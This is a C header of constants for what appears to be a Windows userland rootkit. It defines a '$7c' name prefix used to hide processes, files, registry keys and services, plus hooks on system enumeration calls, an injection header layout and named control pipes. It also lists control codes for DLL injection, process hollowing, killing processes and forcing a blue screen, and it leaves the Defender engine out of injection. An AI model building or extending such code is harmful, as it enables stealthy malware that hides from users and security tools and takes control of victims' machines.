#ifndef _CTDEF_H
#define _CTDEF_H

// These preprocessor definitions must match the constants in CTConst.cs

/// <summary>
/// The prefix for name based hiding (e.g. processes, files, etc...).
/// </summary>
#define HIDE_PREFIX								L"$7c"
/// <summary>
/// The length of the hide prefix, excluding the terminating null character.
/// </summary>
#define HIDE_PREFIX_LENGTH						(sizeof(HIDE_PREFIX) / sizeof(WCHAR) - 1)

/// <summary>
/// The offset where the ct header is stored in the main module of the injected process.
/// </summary>
#define CT_HEADER_OFFSET						40
/// <summary>
/// Offset of the signature (WORD) inside the ct header.
/// </summary>
#define CT_HEADER_SIGNATURE_OFFSET				0
/// <summary>
/// Offset of the detach function pointer (DWORD64) inside the ct header.
/// </summary>
#define CT_HEADER_DETACH_OFFSET					2
/// <summary>
/// Offset of the payload build number (WORD) inside the ct header.
/// A mismatch tells the injector that the in-memory copy is stale.
/// </summary>
#define CT_HEADER_BUILD_OFFSET					10
/// <summary>
/// Offset of the installed feature mask (WORD) inside the ct header.
/// </summary>
#define CT_HEADER_MASK_OFFSET					12
/// <summary>
/// Total size of the ct header in bytes.
/// </summary>
#define CT_HEADER_SIZE							14

/// <summary>
/// Feature mask bit: process enumeration hook (NtQuerySystemInformation and friends).
/// </summary>
#define CT_FEATURE_HIDE_PROCESS					0x0001
/// <summary>
/// Feature mask bit: window enumeration hook (NtUserBuildHwndList). Required for the
/// capture exclusion to reach windows of this process.
/// </summary>
#define CT_FEATURE_HIDE_WINDOW					0x0002
/// <summary>
/// Feature mask bit: window display affinity / taskbar style maintenance.
/// </summary>
#define CT_FEATURE_HIDE_CAPTURE					0x0004
/// <summary>
/// Feature mask bit: file, registry, service, network and user enumeration hooks.
/// </summary>
#define CT_FEATURE_HIDE_OBJECTS					0x0008
/// <summary>
/// Every feature. Used by callers that do not select a subset.
/// </summary>
#define CT_FEATURE_ALL							(CT_FEATURE_HIDE_PROCESS | CT_FEATURE_HIDE_WINDOW | CT_FEATURE_HIDE_CAPTURE | CT_FEATURE_HIDE_OBJECTS)
/// <summary>
/// ct header signature: The process is injected with the ct DLL.
/// </summary>
#define CT_SIGNATURE							0x6374
/// <summary>
/// ct header signature: The process is the ct service process.
/// </summary>
#define CT_SERVICE_SIGNATURE					0x6373
/// <summary>
/// ct header signature: The process is an ct helper file (e.g. TestConsole.exe).
/// </summary>
#define CT_HELPER_SIGNATURE					0x6368

/// <summary>
/// Name for the Windows Service that starts the ct service.
/// </summary>
#define CT_SERVICE_NAME						HIDE_PREFIX L"svc"

/// <summary>
/// Name for the named pipe that notifies the ct service about new child processes.
/// </summary>
#define CHILD_PROCESS_PIPE_NAME					L"\\\\.\\pipe\\" HIDE_PREFIX L"childproc"

/// <summary>
/// Name for the named pipe that receives commands from external processes.
/// </summary>
#define CONTROL_PIPE_NAME						L"\\\\.\\pipe\\" HIDE_PREFIX L"control"

/// <summary>
/// Specifies a list of processes that will not be injected.
/// winlogon.exe should not be injected, as it is the host for the ct service.
/// Add processes that cause problems and recompile.
/// </summary>
#define PROCESS_EXCLUSIONS						{ L"winlogon.exe", L"MsMpEng.exe", L"MSBuild.exe" }

/// <summary>
/// The control code that terminates the ct service.
/// </summary>
#define CONTROL_CT_TERMINATE_SERVICE			0x1001
/// <summary>
/// The control code that uninstalls ct.
/// </summary>
#define CONTROL_CT_UNINSTALL					0x1002
/// <summary>
/// The control code that temporarily pauses injection of new processes.
/// </summary>
#define CONTROL_CT_PAUSE_INJECTION				0x1003
/// <summary>
/// The control code that resumes injection of new processes.
/// </summary>
#define CONTROL_CT_RESUME_INJECTION			0x1004
/// <summary>
/// The control code that injects ct into a specific process, if it is not yet injected.
/// </summary>
#define CONTROL_PROCESSES_INJECT				0x2001
/// <summary>
/// The control code that injects ct into all processes that are not yet injected.
/// </summary>
#define CONTROL_PROCESSES_INJECT_ALL			0x2002
/// <summary>
/// The control code that detaches ct from a specific process.
/// </summary>
#define CONTROL_PROCESSES_DETACH				0x2003
/// <summary>
/// The control code that detaches ct from all processes.
/// </summary>
#define CONTROL_PROCESSES_DETACH_ALL			0x2004
/// <summary>
/// The control code that terminates a process by a specified ID.
/// </summary>
#define CONTROL_PROCESSES_TERMINATE_ID			0x2005
/// <summary>
/// The control code that terminates a process by a specified name.
/// </summary>
#define CONTROL_PROCESSES_TERMINATE_NAME		0x2006
/// <summary>
/// The control code that loads a DLL into a process by using DLL injection.
/// </summary>
#define CONTROL_PROCESSES_LOAD_LIBRARY			0x2007
/// <summary>
/// The control code that executes a file using ShellExecute.
/// </summary>
#define CONTROL_USER_SHELLEXEC					0x3001
/// <summary>
/// The control code that executes an executable using process hollowing.
/// </summary>
#define CONTROL_USER_RUNPE						0x3002
/// <summary>
/// The control code that triggers a BSOD.
/// </summary>
#define CONTROL_SYSTEM_BSOD						0x4001

#endif